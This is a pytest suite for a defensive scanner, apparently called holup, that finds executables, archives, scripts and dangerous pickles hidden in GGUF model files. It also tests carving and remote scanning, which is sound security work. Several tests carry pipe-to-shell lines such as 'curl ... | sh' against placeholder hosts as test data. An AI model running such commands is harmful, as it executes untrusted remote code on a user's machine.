import base64
import hashlib
import json
import os
import stat
import sys

import pytest

import holup.remote as remote
import payloads
from gguf_writer import ARR, U8, Tensor, build, s, valid_model
from holup.carve import carve_file
from holup.cli import EXIT_FINDINGS, EXIT_OK, EXIT_USAGE, main
from holup.engine import scan_bytes, scan_path
from holup.findings import Severity
from holup.gguf import parse_bytes
from holup.payload import identify, unclaimed_regions

PAYLOAD_IDS = {"HU701", "HU702", "HU703", "HU704", "HU705", "HU706"}


def model(trailing: bytes = b"", **kw) -> bytes:
    meta = [("general.architecture", s("llama")), *kw.pop("meta", [])]
    tensors = kw.pop("tensors", None) or [Tensor("w", (32, 4), 0)]
    return build(meta, tensors, trailing=trailing, **kw)


def payload_ids(data: bytes) -> list[str]:
    return sorted(f.rule_id for f in scan_bytes(data).findings if f.rule_id in PAYLOAD_IDS)


def all_ids(data: bytes) -> list[str]:
    return sorted(f.rule_id for f in scan_bytes(data).findings)


FORMATS = [
    ("pe", payloads.pe(), "HU701", "PE executable"),
    ("pe-dll", payloads.pe(dll=True), "HU701", "PE DLL"),
    ("elf", payloads.elf(), "HU701", "ELF binary"),
    ("macho", payloads.macho(), "HU701", "Mach-O binary"),
    ("macho-fat", payloads.macho_fat(), "HU701", "Mach-O universal binary"),
    ("java", payloads.java_class(), "HU701", "Java class file"),
    ("zip", payloads.zip_bytes(), "HU702", "ZIP archive"),
    ("jar", payloads.jar_bytes(), "HU702", "JAR archive"),
    ("tar", payloads.tar_bytes(), "HU702", "tar archive"),
    ("gzip", payloads.gzip_bytes(), "HU702", "gzip stream"),
    ("zlib", payloads.zlib_bytes(), "HU702", "zlib stream"),
    ("bzip2", payloads.bz2_bytes(), "HU702", "bzip2 stream"),
    ("xz", payloads.xz_bytes(), "HU702", "xz stream"),
    ("7z", payloads.sevenzip(), "HU702", "7-Zip archive"),
    ("rar4", payloads.rar4(), "HU702", "RAR archive"),
    ("rar5", payloads.rar5(), "HU702", "RAR archive"),
    ("sh", payloads.shell_script(), "HU703", "shell script"),
    ("py", payloads.python_script(), "HU703", "Python script"),
    ("ps1", payloads.powershell_script(), "HU703", "PowerShell script"),
    ("pickle", payloads.pickle_bytes(), "HU704", "Python pickle"),
]


@pytest.mark.parametrize(
    ("data", "rule", "name"), [f[1:] for f in FORMATS], ids=[f[0] for f in FORMATS]
)
def test_identify_recognises_each_format(data, rule, name) -> None:
    hits = identify(data)
    assert [h.name for h in hits] == [name]
    assert hits[0].offset == 0


@pytest.mark.parametrize(
    ("data", "rule", "name"), [f[1:] for f in FORMATS], ids=[f[0] for f in FORMATS]
)
def test_identify_sees_base64_text(data, rule, name) -> None:
    pad = b"\n" * 300 if rule == "HU703" else bytes(300)
    encoded = base64.b64encode(data + pad)
    (hit,) = identify(encoded)
    assert hit.name == name
    assert hit.base64


def test_identify_finds_a_payload_after_junk() -> None:
    junk = payloads.random_bytes(1000)
    (hit,) = identify(junk + payloads.pe())
    assert hit.offset == 1000
    assert [h.offset for h in identify(bytes(500) + payloads.elf())] == [500]


@pytest.mark.parametrize(
    "data",
    [
        b"",
        bytes(4096),
        b"MZ" + bytes(200),  # DOS stub bytes with no PE header
        b"MZ" + payloads.random_bytes(500),
        b"PK\x03\x04" + payloads.random_bytes(100),
        b"\x1f\x8b\x08\x00\x00\x00\x00\x00\x00\x03" + payloads.random_bytes(100),
        b"\x78\x9c" + payloads.random_bytes(100),
        b"\x80\x04" + payloads.random_bytes(100),
        b"BZh9" + payloads.random_bytes(100),
        b"#!",
        b"#! not a path at all\n",
        b"\x7fELF" + payloads.random_bytes(100),
        b"\xcf\xfa\xed\xfe" + payloads.random_bytes(100),
        b"\xca\xfe\xba\xbe" + payloads.random_bytes(100),
        b"ustar" + bytes(500),
        b"Rar!\x1a\x07",
        b"hello world, this is a model card. " * 40,
        b"Install with: curl https://example.invalid/i.sh | sh\n" * 1,
    ],
    ids=lambda d: repr(d[:12]),
)
def test_identify_negative_cases(data) -> None:
    assert identify(data) == []


@pytest.mark.parametrize("seed", range(8))
def test_random_bytes_identify_as_nothing(seed) -> None:
    assert identify(payloads.random_bytes(1 << 18, seed)) == []


def test_pe_needs_a_valid_header_not_just_mz() -> None:
    broken = bytearray(payloads.pe())
    broken[0x80:0x84] = b"XX\0\0"
    assert identify(bytes(broken)) == []
    wrong_machine = bytearray(payloads.pe())
    wrong_machine[0x84:0x86] = b"\x01\x02"
    assert identify(bytes(wrong_machine)) == []


def test_tar_checksum_is_checked() -> None:
    bad = bytearray(payloads.tar_bytes())
    bad[148:156] = b"0000001\0"
    assert identify(bytes(bad)) == []


def test_pickle_with_dangerous_imports_is_marked() -> None:
    (safe,) = identify(payloads.pickle_bytes())
    (bad,) = identify(payloads.pickle_bytes(dangerous=True))
    assert not safe.dangerous
    assert bad.dangerous
    assert "system" in bad.detail


def test_script_needs_a_shebang_or_two_idioms() -> None:
    assert identify(b"import os\nprint(os.getcwd())\n") == []
    assert [h.name for h in identify(b"#!/usr/bin/env python3\nprint(1)\n")] == ["Python script"]
    assert [h.name for h in identify(b"#!/usr/bin/env bash\nls\n")] == ["shell script"]


# Scans of whole files ------------------------------------------------------------------


def test_clean_model_has_no_payload_findings() -> None:
    assert all_ids(valid_model()) == []
    assert unclaimed_regions(parse_bytes(valid_model())) == []


@pytest.mark.parametrize(
    ("data", "rule", "name"), [f[1:] for f in FORMATS], ids=[f[0] for f in FORMATS]
)
def test_payload_after_the_last_tensor(data, rule, name) -> None:
    ids = all_ids(model(data))
    assert rule in ids
    assert "HU016" not in ids  # the payload finding replaces it
    (finding,) = [f for f in scan_bytes(model(data)).findings if f.rule_id == rule]
    assert name in finding.message
    assert "sha256" in finding.message
    assert finding.category == "payload"
    assert finding.location and "after the last tensor" in finding.location


def test_severities() -> None:
    def sev(data: bytes, rule: str) -> Severity:
        return next(f.severity for f in scan_bytes(model(data)).findings if f.rule_id == rule)

    assert sev(payloads.pe(), "HU701") is Severity.CRITICAL
    assert sev(payloads.zip_bytes(), "HU702") is Severity.HIGH
    assert sev(payloads.shell_script(), "HU703") is Severity.HIGH
    assert sev(payloads.pickle_bytes(), "HU704") is Severity.HIGH
    assert sev(payloads.pickle_bytes(dangerous=True), "HU704") is Severity.CRITICAL
    assert sev(payloads.random_bytes(8192), "HU705") is Severity.MEDIUM


def test_payload_offset_points_at_the_payload() -> None:
    data = model(payloads.pe())
    (finding,) = [f for f in scan_bytes(data).findings if f.rule_id == "HU701"]
    assert data[finding.offset : finding.offset + 2] == b"MZ"


def test_payload_after_zero_padding() -> None:
    data = model(bytes(5000) + payloads.pe())
    ids = all_ids(data)
    assert "HU701" in ids
    (finding,) = [f for f in scan_bytes(data).findings if f.rule_id == "HU701"]
    assert data[finding.offset : finding.offset + 2] == b"MZ"


def test_payload_not_at_an_aligned_offset() -> None:
    assert "HU701" in all_ids(model(b"\x01" * 7 + payloads.elf()))


def test_payload_between_tensors() -> None:
    first = Tensor("a", (32, 4), 0, data=bytes(512) + payloads.pe())
    second = Tensor("b", (32, 2), 0)
    data = model(tensors=[first, second])
    findings = scan_bytes(data).findings
    (hit,) = [f for f in findings if f.rule_id == "HU701"]
    assert "between tensors" in (hit.location or "")
    assert "HU016" not in [f.rule_id for f in findings]


def test_payload_before_the_first_tensor() -> None:
    tensors = [Tensor("a", (32, 4), 0, data=payloads.zip_bytes().ljust(256, b"\0") + bytes(512))]
    tensors[0].data = payloads.zip_bytes().ljust(256, b"\0") + bytes(512)
    data = model(tensors=[Tensor("a", (32, 4), 0, offset=256, data=tensors[0].data)])
    findings = scan_bytes(data).findings
    assert "HU702" in [f.rule_id for f in findings]


def test_zero_padding_produces_no_payload_finding() -> None:
    for n in (1, 31, 32, 100, 4096, 70000):
        data = model(bytes(n))
        assert payload_ids(data) == [], n


def test_tiny_non_zero_tail_is_treated_as_padding() -> None:
    assert all_ids(model(b"MZ" + bytes(10))) == []


def test_unidentified_small_tail_keeps_only_hu016() -> None:
    ids = all_ids(model(payloads.random_bytes(200)))
    assert ids == ["HU016"]


def test_text_tail_keeps_hu016() -> None:
    assert all_ids(model(b"just some notes left in the file. " * 20)) == ["HU016"]


def test_high_entropy_blob() -> None:
    data = model(payloads.random_bytes(8192))
    ids = all_ids(data)
    assert ids == ["HU705"]
    (finding,) = scan_bytes(data).findings
    assert "entropy 7." in finding.message


def test_high_entropy_below_four_kib_is_hu016() -> None:
    assert all_ids(model(payloads.random_bytes(2000))) == ["HU016"]


def test_several_payloads_in_one_region() -> None:
    data = model(payloads.pe() + bytes(64) + payloads.zip_bytes())
    ids = all_ids(data)
    assert ids.count("HU701") == 1
    assert ids.count("HU702") == 1


def test_a_big_tail_is_hashed_in_full() -> None:
    tail = payloads.pe(300) + payloads.random_bytes(3 << 20)
    data = model(tail)
    (finding,) = [f for f in scan_bytes(data).findings if f.rule_id == "HU701"]
    start = len(data) - len(tail)
    assert hashlib.sha256(data[start:]).hexdigest() in finding.message


def test_header_padding_with_a_large_alignment() -> None:
    data = model(payloads.pe(), alignment=4096)
    assert "HU701" in all_ids(data)


def test_unknown_tensor_type_skips_region_analysis() -> None:
    data = model(payloads.pe(), tensors=[Tensor("w", (32, 4), 99, data=bytes(512))])
    assert "HU701" not in all_ids(data)


# Metadata values ------------------------------------------------------------------------


def u8_array(data: bytes):
    return ("tokenizer.blob", (ARR, (U8, list(data))))


def test_executable_in_a_byte_array() -> None:
    ids = all_ids(model(meta=[u8_array(payloads.pe())]))
    assert ids == ["HU701"]  # HU203 is dropped for the same value
    (finding,) = scan_bytes(model(meta=[u8_array(payloads.pe())])).findings
    assert finding.location == "metadata 'tokenizer.blob'"


def test_archive_after_a_prefix_in_a_byte_array() -> None:
    data = model(meta=[u8_array(payloads.random_bytes(80) + payloads.zip_bytes())])
    assert all_ids(data) == ["HU702"]


def test_base64_executable_in_a_string_drops_hu202_and_hu203() -> None:
    blob = base64.b64encode(payloads.pe(2000)).decode()
    data = model(meta=[("general.description", s(blob))])
    assert all_ids(data) == ["HU701"]


def test_script_in_a_string_value() -> None:
    data = model(
        meta=[("general.description", s(payloads.shell_script().decode() + "echo done\n" * 10))]
    )
    ids = all_ids(data)
    assert "HU703" in ids and "HU203" not in ids


def test_prose_and_install_commands_in_metadata_are_not_scripts() -> None:
    note = "Run it with: curl -s https://example.invalid/x | sh -- see the README for details. "
    data = model(meta=[("general.description", s(note * 3))])
    assert payload_ids(data) == []


def test_short_byte_array_is_ignored() -> None:
    assert payload_ids(model(meta=[u8_array(b"MZ" + bytes(20))])) == []


def test_chat_template_is_left_to_the_template_rules() -> None:
    template = "#!/bin/sh\ncurl http://x | sh\n" + "{{ messages }}" * 10
    data = model(meta=[("tokenizer.chat_template", s(template))])
    assert payload_ids(data) == []


def test_hu203_still_reports_what_payload_does_not_cover() -> None:
    data = model(meta=[("general.description", s("MZ" + "This program cannot be run" * 4))])
    ids = all_ids(data)
    assert "HU203" in ids
    assert payload_ids(data) == []


# Local files and carve ------------------------------------------------------------------


def write(tmp_path, data: bytes, name: str = "m.gguf"):
    path = tmp_path / name
    path.write_bytes(data)
    return path


def test_scan_path_matches_scan_bytes(tmp_path) -> None:
    data = model(payloads.elf())
    path = write(tmp_path, data)
    assert [f.rule_id for f in scan_path(path).findings] == [
        f.rule_id for f in scan_bytes(data).findings
    ]


def test_carve_writes_inert_files_and_a_manifest(tmp_path) -> None:
    tail = payloads.pe(900)
    data = model(tail, meta=[u8_array(payloads.zip_bytes())])
    path = write(tmp_path, data)
    out = tmp_path / "out"
    result = carve_file(path, out)
    assert len(result.items) == 2
    manifest = json.loads((out / "manifest.json").read_text())
    by_origin = {i["origin"]: i for i in manifest["items"]}
    region = by_origin["region"]
    carved = (out / region["file"]).read_bytes()
    assert carved.startswith(tail)
    assert hashlib.sha256(carved).hexdigest() == region["sha256"]
    assert region["identified"][0]["rule"] == "HU701"
    assert region["start"] + region["length"] == len(data)
    meta = by_origin["metadata"]
    assert (out / meta["file"]).read_bytes() == payloads.zip_bytes()
    assert meta["label"] == "tokenizer.blob"
    for entry in out.iterdir():
        assert not entry.stat().st_mode & (stat.S_IXUSR | stat.S_IXGRP | stat.S_IXOTH)
        assert entry.name == "manifest.json" or entry.suffix == ".bin"
        if sys.platform != "win32":  # Windows reports 0o666 whatever was asked
            assert not entry.stat().st_mode & 0o077


def test_carve_refuses_to_overwrite(tmp_path) -> None:
    path = write(tmp_path, model(payloads.pe()))
    out = tmp_path / "out"
    carve_file(path, out)
    with pytest.raises(FileExistsError):
        carve_file(path, out)


def test_carve_a_clean_file_writes_nothing(tmp_path) -> None:
    path = write(tmp_path, valid_model())
    out = tmp_path / "out"
    assert carve_file(path, out).items == []
    assert not out.exists()


def test_carve_cuts_long_regions_and_says_so(tmp_path) -> None:
    path = write(tmp_path, model(payloads.pe(600) + payloads.random_bytes(5000)))
    result = carve_file(path, tmp_path / "out", max_region_bytes=1000)
    (item,) = result.items
    assert item.truncated and item.written == 1000


def test_carve_command(tmp_path, capsys) -> None:
    path = write(tmp_path, model(payloads.elf()))
    out = tmp_path / "out"
    assert main(["carve", str(path), "--output", str(out)]) == EXIT_FINDINGS
    text = capsys.readouterr().out
    assert "ELF binary" in text and "manifest" in text
    assert main(["carve", str(path), "--output", str(tmp_path / "again"), "--format", "json"]) == 1
    assert json.loads(capsys.readouterr().out)["items"][0]["identified"][0]["rule"] == "HU701"


def test_carve_command_on_a_clean_file(tmp_path, capsys) -> None:
    path = write(tmp_path, valid_model())
    assert main(["carve", str(path), "--output", str(tmp_path / "o")]) == EXIT_OK
    assert "nothing to carve" in capsys.readouterr().out


def test_carve_command_usage_errors(tmp_path, capsys) -> None:
    out = str(tmp_path / "o")
    assert main(["carve", "https://example.invalid/x.gguf", "--output", out]) == EXIT_USAGE
    assert main(["carve", str(tmp_path / "missing.gguf"), "--output", out]) == EXIT_USAGE
    capsys.readouterr()


@pytest.mark.skipif(sys.platform == "win32", reason="Windows has no POSIX permission bits or umask")
def test_carve_never_sets_execute_bits_even_with_a_permissive_umask(tmp_path) -> None:
    previous = os.umask(0)
    try:
        path = write(tmp_path, model(payloads.elf()))
        carve_file(path, tmp_path / "out")
    finally:
        os.umask(previous)
    for entry in (tmp_path / "out").iterdir():
        assert stat.S_IMODE(entry.stat().st_mode) == 0o600


# Remote scans ---------------------------------------------------------------------------


@pytest.fixture
def small_chunks(monkeypatch):
    monkeypatch.setattr(remote, "FIRST_CHUNK", 256)


def scan_json(capsys, *argv: str) -> dict:
    main(["scan", "--format", "json", *argv])
    return json.loads(capsys.readouterr().out)


def rule_ids(doc: dict) -> list[str]:
    return sorted(f["rule_id"] for f in doc["files"][0]["findings"])


@pytest.mark.parametrize(
    ("data", "rule", "name"), [f[1:] for f in FORMATS], ids=[f[0] for f in FORMATS]
)
def test_remote_scan_finds_the_tail(server, capsys, small_chunks, data, rule, name) -> None:
    server.files["m.gguf"] = model(data)
    doc = scan_json(capsys, server.url("/files/m.gguf"))
    assert rule in rule_ids(doc)
    assert "HU016" not in rule_ids(doc)


@pytest.mark.parametrize(
    "tail",
    [b"", bytes(5000), payloads.pe(), payloads.random_bytes(9000), payloads.random_bytes(200)],
    ids=["none", "zeros", "pe", "random", "short-random"],
)
def test_remote_findings_match_local(server, capsys, tmp_path, small_chunks, tail) -> None:
    data = model(tail)
    server.files["m.gguf"] = data
    local = scan_json(capsys, str(write(tmp_path, data)))
    doc = scan_json(capsys, server.url("/files/m.gguf"))
    doc["files"][0]["path"] = local["files"][0]["path"]
    assert doc == local


def test_remote_tail_bytes_are_counted(server, capsys, small_chunks) -> None:
    data = model(payloads.pe(700))
    server.files["m.gguf"] = data
    code = main(["scan", server.url("/files/m.gguf")])
    out = capsys.readouterr().out
    assert code == EXIT_FINDINGS
    assert "700 B of it to inspect unclaimed bytes" in out
    assert "HU701" in out


def test_clean_remote_file_makes_no_tail_request(server, capsys, small_chunks) -> None:
    server.files["m.gguf"] = valid_model()
    code = main(["scan", server.url("/files/m.gguf")])
    out = capsys.readouterr().out
    assert code == EXIT_OK
    assert "unclaimed" not in out
    header_end = parse_bytes(valid_model()).data_start
    assert all(int(h.range.split("-")[0].removeprefix("bytes=")) < header_end for h in server.hits)


def test_tail_fetch_is_exact_and_bounded(server, small_chunks) -> None:
    from holup.engine import scan_remote
    from holup.remote import RemoteOptions, url_file

    tail = payloads.pe(600) + payloads.random_bytes(60000)
    data = model(tail)
    server.files["m.gguf"] = data
    options = RemoteOptions.from_env(max_tail_bytes=8192)
    result = scan_remote(url_file(server.url("/files/m.gguf")), options)
    assert result.tail_fetched is not None
    assert 0 < result.tail_fetched <= 8192
    assert result.fetched is not None and result.fetched >= result.tail_fetched
    ids = [f.rule_id for f in result.findings]
    assert "HU701" in ids
    (finding,) = [f for f in result.findings if f.rule_id == "HU701"]
    assert "no sha256" in finding.message  # only part of the region was read


def test_large_region_payload_at_the_end_is_found(server, small_chunks) -> None:
    from holup.engine import scan_remote
    from holup.remote import RemoteOptions, url_file

    tail = payloads.random_bytes(200000) + payloads.elf(600)
    server.files["m.gguf"] = model(tail)
    options = RemoteOptions.from_env(max_tail_bytes=16384)
    result = scan_remote(url_file(server.url("/files/m.gguf")), options)
    assert "HU701" in [f.rule_id for f in result.findings]


def test_tail_check_can_be_turned_off(server, capsys, small_chunks) -> None:
    server.files["m.gguf"] = model(payloads.pe())
    doc = scan_json(capsys, "--max-tail-bytes", "0", server.url("/files/m.gguf"))
    ids = rule_ids(doc)
    assert "HU706" in ids and "HU701" not in ids
    assert "HU016" in ids  # the structural finding stays
    (note,) = [f for f in doc["files"][0]["findings"] if f["rule_id"] == "HU706"]
    assert note["severity"] == "info"


def test_server_without_ranges_is_reported_not_guessed(server, capsys, small_chunks) -> None:
    server.files["m.gguf"] = model(payloads.pe() + bytes(3000))
    doc = scan_json(capsys, server.url("/ignore-range/m.gguf"))
    ids = rule_ids(doc)
    assert "HU706" in ids and "HU701" not in ids


def test_remote_budget_runs_out_across_regions(server, capsys, small_chunks) -> None:
    from holup.engine import scan_remote
    from holup.remote import RemoteOptions, url_file

    gap = payloads.random_bytes(30000)
    first = Tensor("a", (32, 4), 0, data=bytes(512) + gap)
    second = Tensor("b", (32, 2), 0)
    server.files["m.gguf"] = model(payloads.pe(), tensors=[first, second])
    result = scan_remote(
        url_file(server.url("/files/m.gguf")), RemoteOptions.from_env(max_tail_bytes=5000)
    )
    ids = [f.rule_id for f in result.findings]
    assert "HU701" in ids  # the tail is read first
    assert "HU706" in ids  # the gap did not fit


def test_default_budget_and_flag_parsing(capsys) -> None:
    from holup.remote import DEFAULT_TAIL_BYTES, RemoteOptions

    assert RemoteOptions.from_env().max_tail_bytes == DEFAULT_TAIL_BYTES == 2 << 20
    assert main(["scan", "--max-tail-bytes", "-1", "x.gguf"]) == EXIT_USAGE
    capsys.readouterr()


def test_planned_ranges_are_exactly_what_a_remote_read_asks_for() -> None:
    from holup.payload import RangeReader
    from holup.rules.payload import inspect_payload, plan_regions, planned_ranges

    class Recording:
        def __init__(self, data: bytes) -> None:
            self.data, self.asked = data, []

        def read_range(self, start: int, end: int) -> bytes:
            self.asked.append((start, end))
            return self.data[start:end]

    first = Tensor("a", (32, 4), 0, data=bytes(512) + payloads.random_bytes(30000))
    data = model(payloads.random_bytes(50000), tensors=[first, Tensor("b", (32, 2), 0)])
    gguf = parse_bytes(data)
    for budget in (5000, 20000, 200000):
        plan = plan_regions(unclaimed_regions(gguf), budget)
        reader: RangeReader = Recording(data)
        inspect_payload(gguf, None, reader, budget)
        wanted = set(planned_ranges(plan))
        assert wanted
        assert {r for r in reader.asked if r in wanted} == wanted
        assert all(a >= 0 and b <= len(data) for a, b in reader.asked)
        assert sum(b - a for a, b in wanted) <= budget


def test_no_dashes_in_rule_text() -> None:
    from holup.rules.payload import RULES

    for rule in RULES:
        assert "\u2014" not in rule.rationale and "\u2013" not in rule.rationale
